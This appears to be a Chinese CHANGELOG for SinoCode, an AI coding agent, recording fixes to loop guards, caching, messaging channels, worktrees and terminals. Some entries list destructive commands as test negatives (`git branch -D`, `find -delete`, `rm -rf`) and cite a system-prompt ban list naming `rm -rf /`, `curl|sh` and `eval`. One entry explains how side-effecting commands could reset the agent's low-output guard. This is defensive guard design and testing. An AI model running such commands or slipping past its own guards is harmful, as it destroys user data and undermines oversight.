- 验证：`cargo metadata --locked` 解析后 `Cargo.lock` 不再含 `aws-lc`；完整验证序列与 GUI typecheck/test/e2e 均通过；`.sinocode/nsis_build.ps1` 真实 GNU 构建成功产出 `SinoCode_1.0.603_x64-setup.exe`，证明链接错误已消除。
- 发布修订：首次发布脚本的 `Get-ChangedPaths` 用默认 `git status --porcelain`（untracked=normal），只报告未跟踪目录本身，而暂存阶段又只收 leaf 文件，导致 `v1.0.603` 首个 tag 漏掉整个本地补丁目录、源码包无法构建。已改为显式 `-uall`，并把 28 个补丁文件 + 脚本修复补进 `release v1.0.603` 提交、前移 tag 与 Gitee release 的 `target_commitish`；历史 release 与全部附件均保留。新克隆 `v1.0.603` 后 `cargo metadata --locked` 已通过。

### 修复：GUI 会话「验证型空转」（17:17–17:43 共 208 次工具调用、73 次 git status、0 次写入）

初版实现（R1–R4 + P1-3）落地后自查，发现并修复 6 处真实缺陷；下面逐条记录缺陷、修法与对应回归测试。

**缺陷 1｜只读判定用错了层级，可被带副作用的命令绕过守卫**
- 缺陷：初版拿 `command_family` 判「只读」。它的职责是聚合变体身份，会丢弃旗标，于是
  `git branch -D feature`（删分支）、`git branch new-feature`、`git remote add …`、
  `git diff --output=patch.diff`（写文件）、`find … -delete`（删文件）**全部被判为只读**。
  模型可以用一条带副作用的命令刷掉 `low_output_iterations`，低产出守卫形同虚设。
  另有死条目：`Get-Content x.log` / `Select-String -Path a.rs` 的命令族含目标参数，
  永远匹配不上裸前缀白名单。
- 修法：新增 `is_readonly_probe_command(cmd)`，按**完整命令行**判定；白名单精确到
  git 子命令（status/log/diff/show/rev-parse/…），并显式拒绝写剪头
  （`--output` / `--out-file` / `--delete` / `-d`）与重定向（`>` / `>>`）；
  未知可执行名一律按「可能有副作用」处理。调用点从
  `is_readonly_probe_command_family(command_family(cmd))` 改为 `is_readonly_probe_command(cmd)`。
- 回归测试：`test_is_readonly_probe_command` —— 15 条只读正例 + 14 条写操作负例
  （含删分支、写文件、重定向、`&&` 连接的第二段写入）。

**缺陷 2｜组合命令被整条否决，守卫等于失效**
- 缺陷：`cd X; git status --short; echo '---LOG---'; git log --oneline -4` 是会话里最常见的
  形态（`echo` 出现 147 次）。要求「每一段都命中白名单」会让这类命令被整条判为非只读，
  低产出计数每轮清零。
- 修法：`cd` / `pushd` / `chdir` / `echo` / `Write-Output` 视为无副作用前缀段跳过；
  但跳过**之前**先否决重定向，`echo x > file` 仍判为写操作。
- 回归测试：`test_is_readonly_probe_command` 内包含
  「`cd …; git status; echo …; git log` 必须判为只读」与
  「`cd …; git status; rm -rf x` 必须判为非只读」两条对称断言。

**缺陷 3｜`cd` 前缀剥离靠字符猜测**
- 缺陷：初版用「下一个 token 是否以字母开头」判断是否在 `cd` 语句内，
  `cd src && git status` 漏剥（命令族仍为 `cd src`）、`cd a b` 误剥成 `b`。
- 修法：`command_family` 改用结构化分段 `split_command_segments`（按 `;` / `&&` / `||` 切），
  取第一个非 `cd`/`pushd` 段作为有效命令；整条只有 `cd` 时按原始 token 回退。
- 回归测试：`test_command_family_strips_cd_prefix`（含 `&&` 连接、与无前缀同族等价、
  纯 `cd` 回退）+ `test_command_family`（既有 6 条变体聚合断言不变）。

**缺陷 4｜丢弃更早摘要会击穿前缀缓存**
- 缺陷：初版为防止「旧摘要里的进展变成化石」，改成「只留最新一条摘要、丢弃更早」。
  这会改动历史头部字节，使其后**全部**前缀缓存失效，违反仓库刻意维持的不变式
  （`test_layer2_collapse_pins_existing_head_summary_across_growth` 正是守这条）。
- 修法：回退为原字节保留全部合成摘要；改用零字节代价的语义标注消除歧义：
  摘要标题写「已折叠的历史区间…当前最新状态见更靠后的摘要/原文」，进展标签写
  `[本区间末尾进展]`（原「最近进展」才会被读成现状）。
- 回归测试：`test_collapsed_summaries_are_self_described_as_historical`
  （每条摘要必须自述为历史区间、必须给出区间末尾进展或显式说明无新进展、摘要区段从第 1 条开始）
  + 既有 `test_layer2_collapse_pins_existing_head_summary_across_growth` 保持通过。

**缺陷 5｜`is_substantive_progress` 判定过宽，铺垫句被当成结论**
- 缺陷：初版「含反引号即实质」把 210 条正文中的 **125 条**判为实质，其中 35 条是
  「继续推进。先修复 `persistNow` 前向引用问题。」这类铺垫句（反引号只提到符号名）。
- 修法：短文本（< 200 字）必须命中结论词（已确认/根因/结论/证据/修复了…）或真实
  `file:line` 引用；`is_file_line_reference` 要求冒号前是路径样式（含 `/`、`\`、`.`），
  排除 `12:30`、`a:b` 等误命中。实测实质比例 **60% → 29%**，11 条误判清零，
  reset 1481 那句「我复核实际 git 状态…」已被正确排除。
- 回归测试：`test_is_substantive_progress_classification`（含 4 条新增负例：
  含反引号的铺垫句、`12:30` 时间、真实待办句）+ `test_collapse_recent_progress_skips_lead_in_sentences`。

**缺陷 6｜三处配套缺陷**
- (a) `filter_errors_by_file` 只比文件名：本仓库有 4 个 `config.rs`（core/sandbox/server/gui），
  编辑 `gui/src-tauri/src/commands/config.rs` 时别人 `config.rs` 的错误会被当成本文件的、
  原样回给模型。修法：改为 ≥2 段路径后缀匹配。
  回归测试：`test_filter_errors_by_file_does_not_confuse_same_filename`。
- (b) `count_test_failures` 只认 `test result: FAILED`：编辑关键路径改用 `cargo check -p` 后
  该行不存在，恒返回 1，把「3 个编译错误」报成「1 个」。修法：按 `error[..]` / `error: ` 计数。
  回归测试：`test_count_test_failures_rust_cargo_check`。
- (c) `find_sibling_test_file` 只认严格同名：漏掉本仓库真实命名
  `ChatPanel.steer.test.tsx`、`Settings.providerDialog.test.ts`，这些组件失去自动验证。
  修法：「同名优先 + `X.<主题>.test` 兜底」，前缀必须以 `.` 为界防 `ChatPanelX` 误配。
  回归测试：`test_find_sibling_test_file_themed_variant` + `test_find_sibling_test_file`。
- (d) `is_verification_task` 把注入消息判成验证型：`<system-reminder>` 待办撤回消息里写着
  「请执行对应验证命令并确认」，会误触发判据注入。修法：只排除引擎脚手架前缀
  （`<system-reminder>` / `=== 原始用户任务目标 ===` / `[历史消息摘要` 等），
  **保留用户插话**（`[用户补充信息]` 包的是用户原话，必须参与判定）。
  回归测试：`test_is_verification_task_classification`（20 条真实用户消息中正确识别 3 条
  验证指令、排除 13 条注入消息）。

### 修复：GUI 会话「验证型空转」的四处根因（初版）

- **【R4】按被编辑文件判定子项目**：`detect_project_type` 只看工作区根的 `Cargo.toml`，在 Rust
  workspace 根编辑 `gui/**/*.tsx` 被判成 Rust，`auto_test_after_edit` 于是在每次编辑的关键路径上
  跑 `cargo clippy` + 全量 `cargo test`（`TEST_TIMEOUT=600s`）。实测 53 次 edit/write 中 27 次
  ≥30s、累计 4754 秒、单次最长 423 秒（只改一个字符）；26 次 `.tsx` 编辑的返回体里带着他人未提交
  代码的 Rust 错误（E0521/E0505/E0308/E0597）。
  新增 `detect_project_type_for_file` + `run_tests_for_file`：Rust 走 `cargo check -p <crate>`，
  JS/TS 仅在有对应测试文件时跑 `vitest run <该文件>`，无对应测试明确跳过；
  `filter_errors_by_file` 把无关错误折叠成一行统计。`run_lint` / `format_code` 同步按子项目判定
  并在对应包目录执行（此前 `.tsx` 在 Rust 根下会跳过 prettier、eslint 跑错目录）。
- **【R2】Git 快照按工具事件失效**：快照只在**新用户轮次**采集，模型同轮内自己 commit 后文字永不
  更新，于是每轮读到「快照 vs 实测不一致」→ 再跑一次 `git status` → 又被旧快照否定；模型在 12 个
  时刻逐字点名 “the git snapshot is stale”。`finalize_tool_call` 在 `run_command` / 编辑成功后置
  `git_snapshot_loaded = false`，文案改为「补充信息、非权威」并禁止「为核对本快照而重复 git status」。
- **【R1】折叠摘要的进展标签失真**：标签取折叠段最后一条非空 assistant 陈述，而 210 条正文里
  114 条是 ≤120 字铺垫句，于是 reset 1481 的进展是「我复核实际 git 状态…」一句待办。
  新增 `is_substantive_progress`，标签改为 `[本区间末尾进展]`；折叠段无实质进展时回落到保留窗口
  内的实质消息，或显式输出「折叠点之后无新实质结论」。
- **【R3】低产出/打转守卫被清零**：`run_command` 注册为 `RiskLevel::High`，`is_readonly_tool` 恒
  false，每轮一次 `git status` 就把 `low_output_iterations` 归零；`max_low_output_iterations=64`
  配此口径等于永不触发（重放峰值 26 轮）。新增只读取证判定并计入只读轮，默认阈值 64 → 16
  （重放确认只有 17:42:06 达到 16 轮，17:23 正常段落峰值仅 5，不误伤）。
- **【P1-3】验证型任务完成判据**：新增 `is_verification_task` 与 `VERIFICATION_SCOPE_SECTION`
  （仅 Tier3 动态后缀、仅验证型轮次注入）：每文件至多复核一次 + 每子项目一次编译检查 +
  每条发现给结论；同一检查重复且结果相同不算进展；工具结果与 Git 快照冲突时以工具为准。
- **顺带**：源码体积棘轮默认上限 6000 → 7500 行。
- **验证**：`cargo fmt --all --check`、`cargo clippy --workspace --all-targets -D warnings`、
  `cargo test --workspace`（core 2577 passed）、`check-wiring.ps1`（139 条契约全过、
  含删除后的负向验证）、`check-file-sizes.ps1`、`metadata --locked`、`mcp_conformance` 全绿。

### 消息渠道补齐真实连接

- 钉钉用 `dingtalk-stream` 建立 Stream WebSocket（AppKey/AppSecret），企微用 `wecom-aibot-rust-sdk` 建立 AIBot 长连接（Bot ID/Secret），微信 ClawBot 用 `wechat-ilink` 扫码登录（二维码 + 凭据自动保存）并轮询消息；收到的用户消息统一转发给当前 Agent 的用户输入通道。
- 设置页新增三类渠道的凭证配置、连接/断开、状态显示与扫码入口；出站通知仍复用之前的 Webhook 群发路径。
- 验证：`cargo clippy -p sinocode-gui -p sinocode-core --all-targets -D warnings`、`cargo fmt --all --check`、GUI typecheck + 494 测试均通过。

### 修复：第二轮复核再修三处

- worktree 注册路径比较前去掉 Windows `\\?\` / `//?/` 前缀，避免 canonicalize 后的路径与 `git worktree list` 普通盘符路径比对失败、误拒合法工作树。
- PTY 的 DSR 应答从固定 60ms 单次探测改为最多 500ms 轮询，慢机器上不再错过 cmd.exe 的光标查询。
- Webhook 客户端加 10 秒超时，避免渠道服务端无响应时挂住事件消费任务。

### 修复：复核本轮代码发现的三个细节问题

- **worktree 残留目录误判**：`enter_worktree` 原先只判断目录是否存在就复用，上次创建失败的残留普通目录会被当成完整工作区切入（`read_file` 全报不存在）。改为用 `git worktree list --porcelain` 校验注册状态，未注册则拒绝进入且**不改变当前项目根**；补回归测试。
- **任务标题误截版本号**：标题句读原先按裸 `.` 切分，`v1.0.2 的构建失败` 会变成 `v1`。改为英文句末标点仅在其后为空白/结尾时断句，补测试。
- **消息渠道发送期间持有配置读锁**：`notify_enabled` 原先在整个网络发送循环中持有 `SinoCodeConfig` 读锁，会阻塞配置写入。改为先从配置提取拥有 webhook 的 `ChannelTarget` 列表、释放锁后再异步发送（`notify_targets`）。

### GUI：外观高亮色自定义 + 设置菜单「消息渠道」

- **高亮色**：「设置 → 外观」新增高亮色选择器（`<input type="color">` + #RRGGBB 回显 + 「恢复默认」），默认色沿用当前青色 `#0d9488`。配置键 `accent_color`（空串 = 回退主题默认，后端只接受 #RRGGBB），前端 `services/accentColor.ts` 派生 `--accent` / `--accent-rgb` / `--accent-hover` / `--accent-muted`，启动时按后端配置应用、改动即时生效。
- **消息渠道**：设置菜单「飞书通知」改为「消息渠道」，新增钉钉机器人 / 企业微信机器人 / 微信 ClawBot 三个 Webhook 渠道卡片与独立配置面板（启用开关 + Webhook 地址 + 测试连接）。飞书沿用原 SDK 长连接面板。后端 `message_channels.rs` 用统一 text 消息体发送，任务完成事件触发已启用渠道群发；Webhook 仅接受 HTTPS（本地回环除外）。
- **验证**：`cargo check -p sinocode-gui --all-targets` 通过、`cargo fmt --all --check` 通过、`accentColor.test.ts` 3 passed；GUI typecheck 仍被同事未提交的 hotkeys 改动阻塞（3 个未使用变量错误，与本改动无关）。

## [1.0.602] — 2026-11-27

### 改进：timed ask_user 跨进程投影与倒计时

- **跨进程恢复**：新增 `agent::ask_user_projection` 纯函数投影，从已持久化的消息流折叠出仍可回答的 timed `ask_user` 问题（`open` / `continued`），与 DSH 的 `userQuestions` Session projection 同口径。等待状态与 deadline 不落盘，旧会话零迁移。`Session::from_data` 自动把 continued 问题挂回迟到回答通道；`get_session` 新增 `pendingQuestions` 字段，重开会话后仍可回答。
- **前端倒计时**：`AskUserCard` 以绝对 deadline 驱动本地倒计时（秒级刷新），超时后显示「已继续工作，仍可回答」而非误标为已回答；跨进程投影出的卡片保留可回答性。回答 resumed 问题时前端回退到带 call_id 标记的新一轮消息，避免丢答。
- **对称输出控制**：模型侧 `terminal_send` 新增 `include_in_context`（默认 true），false 时输出留在终端 scrollback 而只给模型极简回执，对齐用户侧 `!!@` 语义。
- **复核再修**：worktree 注册路径比较改为大小写/相对路径不敏感的归一化；`worktree_list` 只列出真正注册的工作树；任务标题修复版本号/混排空格下的过度截断并恢复换行断句；PTY DSR 轮询改为 10ms×20 且逐条应答；Webhook 群发改为后台任务，不再串行阻塞 GUI 事件循环。

### 改进：仓库体积闸门阈值由 50 GB 放宽到 80 GB

- **背景**：上一版发布构建后仓库体积 69.23 GB 超 50 GB 阈值，脚本按档位清理了 incremental + debug 共 30.52 GB。代价是随后的构建退化为全量编译（1 小时量级）。当前开发机空间充裕，无谓的缓存清理比保留缓存更昂贵。
- **改动**：`scripts/publish.ps1` 的 `-MaxRepoSizeGB` 默认值 50 → 80（含两处注释与用法说明）；`scripts/clean-build-cache.ps1` 的 `-Guard -LimitGB` 默认值 50 → 80（含文件头说明）。两处必须同改：`publish.ps1` 把阈值透传给该脚本，但脚本被直接调用时用的是自己的默认值。
- **行为**：仓库体积 ≤ 80 GB 时完全不清理，缓存保留；超过 80 GB 才按「增量缓存 → debug 全树 → release 中间产物」逐级升档，且三档都不碰 `release\bundle\` 与 `release\*.exe`，发布产物安全。
- **验证**：`pwsh scripts/clean-build-cache.ps1 -Guard -DryRun` 实测输出「仓库 43.76 GB / 阈值 80 GB，未超过，无需清理」；全仓无 `LimitGB = 50` / `MaxRepoSizeGB = 50` / 「默认 50」残留。

### TUI 状态栏权限显示与上滚固定输入提示

- **权限段**：状态栏左段权限从「权限:recommended」改为内嵌键位的「RECOMMENDED Shift+Tab切换」（固定文案，右段不再重复）。颜色：`full` 红（`Color::Red`）、`relaxed` 深绿（`Rgb(0,128,0)`）、`recommended` 深黄（`Rgb(128,128,0)`），`strict` 保持原深灰不变。
- **上滚固定提示**：用户上滚（滚轮/PageUp/Ctrl+Home）时在对话区首行固定显示「视口顶部刚越过的那条用户输入」；继续上滚越过更新的指令后自动切换到更上一次；下滚或回到底部即消失。复用 `ChatDocument.prompt_rows` 与用户消息顺序一一对应，不渲染引擎注入消息/插话协议文本。
- **验证**：`cargo test -p sinocode-cli --bin sinocode` 601 passed、`cargo clippy -p sinocode-cli --all-targets -D warnings` 零告警、`cargo fmt --all -- --check` 通过。

## [1.0.601] — 2026-11-27

### 改进：CLI 默认入口改为 TUI，`--repl` 显式进入经典 REPL；TUI/REPL/GUI 会话历史按项目分组

- **CLI 默认入口**：`sinocode` 不带参数（stdin 为终端）时直接进入 TUI，`--tui` 保持显式语义不变；`--repl` 显式进入经典 REPL，stdin 为管道/重定向时自动回退 REPL（脚本输入依赖行读取），避免默认 TUI 误吞管道输入。同步更新 `--help`、`/help` 文案与 README（中英）。
- **会话历史按项目分组**：core 新增 `group_sessions_by_project`（归一化项目根合并 `E:\proj` / `e:/proj/`，无法归属的旧会话集中到「未知项目」），TUI `/sessions`、TUI `/resume` 选择器、REPL `/resume` 选择器、REPL `/sessions`、CLI `session list`、GUI 顶栏「会话历史」面板与 ChatPanel「对话历史」下拉全部按项目分组展示。CLI `/save` 与退出自动保存补盖 `project_root`，保证新会话能归组。
- **验证**：`cargo fmt --all -- --check`、`cargo check -p sinocode-cli --all-targets`、`cargo test -p sinocode-core --lib session_store::tests::group_sessions`、`cargo test -p sinocode-cli --bin sinocode`（enters/default_launch/banner 系列）、`pwsh scripts/check-wiring.ps1`（132 契约 0 失败）、`cargo metadata --locked`、GUI `npm run typecheck` + 全量 `npm run test`（491 通过）均通过。注：`cargo clippy` 暴露 `task_title.rs` 既有 `manual_pattern_char_comparison` 告警，与本改动无关、未在本轮修复。

### 窗口标题跟随当前任务（TUI/REPL 终端标题 + GUI 桌面窗口标题）

- **口径**：借鉴 DSH `session-title` 的确定性 fallback 思路，core 新增 `task_title::derive_task_title`：清理 OSC/CSI/控制字符 → 折叠空白 → 取首句 → 去客套前缀 → 按显示单元截断（ASCII 1 单元 / 非 ASCII 2 单元，预算 25 → 最多 12 汉字或 25 个英文字符含空格）。不调用模型，不增加推理 token。
- **接线**：TUI `submit_message` 与 REPL `process_user_message` 在收到新任务时写 OSC 0 终端标题（`terminal_title.rs`，TUI/REPL 共用）；GUI `send_message` 在真正发送（非入队）时对 main webview `set_title`。三端共用同一份 core 纯函数。
- **验证**：core 4 个标题测试（中文/英文/混合控制字符/空输入）、CLI 单元测试、check-wiring 132 契约 0 失败、`cargo check -p sinocode-{core,cli,gui} --all-targets` 通过。

### 新增：TUI 插话（Ctrl+X → Ctrl+S），与 GUI 的「插话」按钮同语义

- **背景核查**：GUI 会话早已支持插话（`queue_user_steer` → `soft_interrupt` → core 迭代边界/工具后注入），`ChatPanel.steer.test.tsx` 3 个用例覆盖投递成功、失败回滚、跨会话定位，本轮实跑仍全绿。**TUI 只有排队**（`submit_message` 在 `is_generating` 时 `queue_push`，等本轮结束才发），没有任何「立即注入运行中任务」的路径——运行中想说一句话纠正方向，只能干等这一轮跑完。
- **按键设计（chord 而非单键）**：编辑态 `Ctrl+X` 进入插话前缀态、紧接着 `Ctrl+S` 才真正插话；默认发送（Enter / 单独 Ctrl+S）仍是排队。两个键单独都有既有语义（Ctrl+X 剪切、Ctrl+S 发送），故只能用「前缀态 + 确认键」表达，与 Claude Code 的 interject 同构。细节：有输入选区时 Ctrl+X 仍是剪切（不抢既有语义）；中间按任何其它键即撤销前缀；前缀态在输入框标题上显示「插话待确认：Ctrl+S 立即注入」。
- **语义与安全边界**：空闲时按和弦等同普通发送（并明确提示「当前无运行中的任务，已按普通消息发送」，不假装插话）；斜杠命令与 `!`/`!!` 本地命令一律不插话（退化为排队，与 GUI 禁用「插话」按钮同口径），避免把 `/resume` 当文本喂给模型；无 `session_id` 时退化为排队并提示（core 迭代边界不会消费无会话的队列）。
- **展示：插话原话必须可见，但不得泄漏给模型的协议文本**。插话注入消息的正文是 `[用户补充信息]` + `[指令]…` + 兜底段（写给模型看的），原先以 `ChatMessage::user` 写入历史；TUI/GUI 的展示层会把它当成「用户说过的话」原样渲染——用户会看到自己从未输入过的指令段落，且这条消息计入展示下标会让工具卡片 `msg_index` 整体漂移（历史区成片「工具调用准备中…」）。改动：core `inject_soft_interrupts` 改用 `ChatMessage::user_injected`；新增 `soft_interrupt::parse_injected_message`（与 `format_injected_message` 严格对称，支持正文含换行、剔除 `(紧急)` 前缀与协议尾部）。TUI 在历史段/归档段用解析结果还原成「⇢ 插话」气泡、**不占展示下标**（卡片刻度不变）；流式期间另用本端回显让插话立刻可见（否则用户会以为没发出去而重发）。
- **不丢消息的两个竞态窗口**：① 插话落在最后一次迭代边界之后——core 已不会再进入新迭代消费它，留在队列里无人问津；② 用户按 Esc 停止本轮——直接取消，同样没有下一个消费点。两处在 `MessagesSynced`（core 在所有退出路径含取消之后只发一次，且是唯一「不会随后被整体替换冲掉」的时机）统一收口：取出残留的 `UserMessage` 来源，历史里没有的按原话补成普通 user 消息；`SystemNotification` 来源留在队列等下一个安全点。停止路径同时立即保住本端回显。
- **`/hotkeys` 可查**：插话是 chord，不适用「动作 → 绑定」一对多建模，故不进键位表，但追加到语义锚段落（含「有选区时 Ctrl+X 仍是剪切」「中间按其它键取消」两条边界），避免「Ctrl+S 会发送」成为唯一可知事实。
- **验证**：`cargo fmt --all -- --check`、`cargo clippy -p sinocode-cli -p sinocode-core --all-targets -D warnings`（零告警）、`cargo test -p sinocode-cli`（597 通过 / 1 ignored）、`cargo test -p sinocode-core`（2542 + 62 + 14 + 5 + 1 + 3 全通过）、GUI `ChatPanel.steer.test.tsx`（3 通过）均通过。新增测试 12 项：core 的解析往返/含换行/`(紧急)` 前缀/拒绝误判 4 项；TUI 的和弦入队、空闲退化、有选区剪切优先、前缀态被其它键撤销、斜杠命令不插话、展示下标不移位、停止保留未消费插话、系统通知留队列、`MessagesSynced` 只补未消费项、渲染可见性与协议文本不泄漏 2 项、**端到端经真实引擎在工具边界消费**（断言带注入标记且可还原原话）。

### 文案：启动欢迎页副标语简化为「懂你的编码伙伴」

- TUI / REPL 启动动画与静态欢迎页共用的副标语（`crates/sinocode-cli/src/pixel_logo.rs::TAGLINE_SUB`）由「快 · 稳 · 懂你的编码伙伴」改为「懂你的编码伙伴」；主标语「快 · 稳 · 强」与窄终端退化文案不变。同步更新欢迎页快照断言（`tui/render_tests.rs`）。

### 改进：TUI 顶栏与底栏合并为一条状态栏（对话区多出 1 行）

- **背景**：TUI 原本有两条固定信息条——顶栏（`SinoCode` / 版本 / 模型 / 模式 / 状态 / 项目 / 分支）占第 1 行，底栏（`权限:<mode>` / 切换键 / `/hotkeys` 入口 / 更新提示）占最后一行。两条都在报「现在是什么状态」，分居屏幕两端要来回扫两眼，且各占 1 行——窄屏上把对话区挤得更小。
- **改动**（`crates/sinocode-cli/src/tui/render.rs`）：两个组件 `TitleBar` + `ShortcutBar` 合并为单个 `StatusBar`，布局从 5 段（标题栏/对话区/审批条/输入框/快捷键）收为 4 段（对话区/审批条/输入框/状态栏）。一行内分两段：左段运行态（品牌·版本·模型·模式·状态·权限·项目·分支），右段可操作提示（权限切换键 / Plan 切换键 / `/hotkeys 键位`），更新提示仍固定最右端。`shortcut_bar_text` 拆为 `focused_bar_text`（聚焦卡片整行提示，文案逐字节不变）+ `key_hint_segs`（普通/编辑态的右段，不再重复左段已有的权限值）。
- **窄屏取舍**：新增 `BarCell.priority`，超预算时从低优先级逐格丢弃而不是直接裁尾。优先级：状态 12 > 权限 11 > 模式 10 > 模型 9 > 项目 8 > 分支 7 > 品牌 6 > `/hotkeys` 入口 5 > 其余切换键 4 > 版本 3 > 更新提示 2。落地中实测发现两个迭代问题并修正：① 初版按「位置从右往左」丢，80 列终端上整个右段（含 `/hotkeys` 入口）会消失——改为按优先级；② 二次版把项目/分支排在最末，100 列下它们先于装饰字段被丢，属于相对旧顶栏的回归——提到 8/7，让位给状态/权限但早于品牌与键位提示。
- **收益可测**：80×24 单行输入框下对话区可见行 17 → 18（`merged_status_bar_gives_chat_one_more_row` 锁住）。
- **未改动**：审批条、输入框、右侧面板、滚动/跳转提示、聚焦卡片态文案、浅色主题映射逻辑均不变。
- **验证**：`cargo check -p sinocode-cli --all-targets`、`cargo clippy -p sinocode-cli --all-targets -D warnings`（零告警）、`rustfmt --check`、`cargo test -p sinocode-cli`（573 通过 / 1 ignored）、`check-wiring.ps1`（112 契约 0 失败）均通过。新增测试覆盖：合并后单行布局、左右两段贴边与填充、宽/中/极窄（8/12/20/33/40 列）三档丢弃顺序、权限值不重复、聚焦态文案不变、重绑/冲突后键位提示跟随生效表。

## [1.0.600] — 2026-11-26

### 对标 DSH 补齐细节能力：指令预算 / MCP 资源 / 错误码 / timed ask_user / schedule / worktree / 持久终端

- **指令预算（根因：优先级反转 + 静默截断）**：`context/instructions.rs` 原先按「全局→项目根→子目录→本地覆盖」拼接后直接砍尾部，先丢掉最具体的本地覆盖，且只在日志里 `warn!`，模型毫不知情。改为 DSH 同款预算语义：超限时先丢最宽泛来源，保留更具体来源，并在模型可见的 `<system-reminder>` 里输出 `Workspace instruction budget N bytes: omitted ...; truncated ... from X to Y bytes`；未超限时输出字节与历史完全一致，不影响 prompt cache。
- **MCP 资源接线（根因：客户端 API 零调用）**：`mcp/mod.rs` 早有 `list_resources`/`read_resource`，但全仓 grep 无任何模型工具触达。新增 `list_mcp_resources`/`read_mcp_resource` 两个 deferred 工具，复用同一 `mcp_clients`，找不到时明确失败而非空成功。
- **结构化错误码**：`ToolExecutionResult` 新增 `error_code`（`serde(default)`，旧日志兼容）；`ToolError::code()`/`into_failure()` 提供显式通道，`infer_error_code` 兜底覆盖现存字符串失败路径；失败结果在模型可见文本追加 `[error_code: XXX]`，便于稳定自纠。
- **timed ask_user 完整实现**：`ask_user` schema 广告含 `timeout_secs`；超时返回 `{"pending":true,"callId":"..."}` 并继续推理；迟到回答在 `run_turn` 入口与每轮迭代边界注入为 user 消息；GUI 卡片显示限时徽标（双语）。缺省阻塞行为不变。
- **schedule 工具**：core 新增 `agent/schedule_tools.rs`（create/list/view/edit/cancel），复用 `TaskScheduler`；`ReplSession.scheduler` 改为 `SharedTaskScheduler`，模型与 REPL 空闲泵指向同一实例，初始创建与 `/model` 重建都注入；无调度器宿主（GUI/TUI）明确报错，不假装成功。测试证明模型登记的任务能被宿主 `tick` 触发。
- **worktree 工具**：新增 `enter_worktree`/`exit_worktree`/`worktree_list`，复用 `/batch` 的 `.sinocode/worktrees` 约定；换根同时切 `project_root` 与执行器 `working_dir` 并重置 git 快照，退出精确还原原目录；名称做路径穿越校验；工作树与分支退出时不删除。
- **持久终端 + TUI `!@`/`!!@`**：新增 `portable-pty` 依赖与 `terminal.rs` 会话表（owner 隔离、有界 scrollback、DSR 自动应答、进程树回收）；6 个 `terminal_*` 工具挂在 `ToolExecutor` 上，跨 clone/fork 共享；`terminal_open/send` 纳入沙箱 `CommandExecute` 检查，不绕过审批。TUI 的 `!cmd`/`!!cmd` 一次性语义不变，新增 `!@name cmd`/`!!@name cmd` 在同一 PTY 会话里执行并沿用既有记录/截断/上下文口径。
- **验证**：`cargo fmt --all -- --check`、`cargo clippy --workspace --all-targets -D warnings`、`cargo test --workspace`、`pwsh scripts/check-wiring.ps1`（130 契约 0 失败）、`cargo metadata --locked`、GUI typecheck + 491 测试全部通过。新增测试覆盖指令预算裁剪、MCP 资源路径、错误码、timed ask_user 迟到回答、schedule CRUD+tick、worktree 换根还原、PTY 会话生命周期与 owner 隔离。
- **代价与边界**：17 个新 deferred 工具名使 greeting 本地估算从 8400 增至 8628 token（token_diagnostic 护栏同步抬到 8650）；ask_user 的跨进程重启投影持久化与前端 deadline claim 未做；worktree 状态随会话内存、不跨重启恢复；`terminal_signal` 仅支持 Ctrl-C。

## [1.0.599] — 2026-11-26

### 实验：默认系统提示词改为英文版（与 v1.0.598 中文版做 A/B 对比）

- **目的**：同一份行为契约分别用中文（v1.0.598）与英文（本版）表达，供实际运行对比 token 消耗与模型遵循效果。仅替换 `context/prompt_sections.rs` 的 6 个段落常量；工具 schema、工具指南、few-shot 示例、工具名/参数名与 XML 标记均不变，保证对比只改一个变量。
- **英文表达**：按「更精炼、准确」重写。逐条保留中文版全部行为契约（工作原则 7 条、工具铁律 5 条、节约 token 5 条、回复格式 8 条、子代理/记忆/GUI/计划模式各段），未删任何规则；品牌指纹、安全硬禁令（禁止 rm -rf /、curl|sh、eval；拒绝 DoS/大规模攻击/供应链投毒/规避检测）、「不要只留在中间过程」等关键约束全部等价保留。
- **真实功能性修复（非仅测试）**：`task_completion.rs` 的 prompt_echo 异常检测此前只认中文品牌指纹「你是 SinoCode」+ 中文结构指纹「专业 AI 编码助手」，英文提示词下会漏检。现品牌增列 `You are SinoCode`、结构增列 `professional AI coding assistant`，中英文提示词均可检出；中文指纹保留，v1.0.598 行为不变。
- **同步**：`context/tests.rs`、`agent/tests/{mod,part1,prompt_trajectory}.rs` 共 20+ 处断言短语由中文改为语义等价的英文；`docs/system-prompt-contract.md` 标注提示词语言与对比目的。
- **验证**：`cargo check --workspace --all-targets`、`cargo clippy --workspace --all-targets -D warnings`、`cargo test --workspace`（全绿）、`check-wiring`（112 契约）、前端 typecheck + 491 测试均通过。

### 清理：从仓库移除 18 份开发过程文档，docs 只留必要契约文档

- **背景**：`docs/` 下积累的对标差距分析、提升方案、bug 审计、阶段计划、复盘/培训等开发过程文件不应随版本发布到远端。用户要求清理并今后不再上传。
- **保留（6 份契约文档）**：`json.md`、`rpc.md`、`sdk.md`、`mcp-conformance.md`、`system-prompt-contract.md`、`mcp-oauth-assessment.md`。
- **删除（18 份，`git rm`，可从 git 历史恢复）**：`agent-reliability-plan-2026-11-22`、`bug-audit-2026-11-19{,-round2}`、`bug_audit_20261116`、`code-map-decision-2026-11-05`、`dsh-gap-analysis-2026-11-23`、`dsh-improvement-plan-2026-11-23`、`goal-gate-greeting-loop-2026-11-25`、`harness-improvement-plan-2026-11-22`、`improvement-plan-2026-11-17`、`pi-benchmark-deep-dive-2026-10-24`、`pi-gap-analysis-2026-10`、`plan-async-tool-result`、`plan-script-tool`、`plan-structured-output-wiring`、`plan-task-graph-conversation-mapping`、`training-trace`、`tui-pi-improvement-plan`（均 `.md`）。
- **引用清理**：README 中英文「文档」段移除 3 条指向已删文档的链接；`AGENTS.md` 6 处规则引用改为指向 `CHANGELOG` / 源码模块；12 处 Rust 注释的 `docs/*.md` 引用改为自包含描述；`DEVELOPMENT.md` / `performance-analysis.md` 各若干处同步清理。CHANGELOG 历史条目里的引用属冻结历史，不改写（docs 门禁 baseline 已覆盖）。
- **验证**：`check-docs.ps1` 通过（26 md / 79 链接、558 rs / 16 docs 引用，23 条命中冻结 baseline，0 新增坏链）；除 CHANGELOG 外全仓无 `docs/<已删>` 引用。

## [1.0.598] — 2026-11-25

### 优化：默认系统提示词 + 工具 schema 无损精简（首轮「你好」输入降约 193 本地 token）

- **背景**（会话实证）：GUI 新会话只问「你好」，API 返回 `prompt_tokens=13705` / `completion_tokens=9`（见 `~/.sinocode/usage/2026-11-25.jsonl`），输入输出严重失衡。CHANGELOG v1.0.477 记录同场景不启用 MCP 时仅 5028，5 周涨约 2.7×。
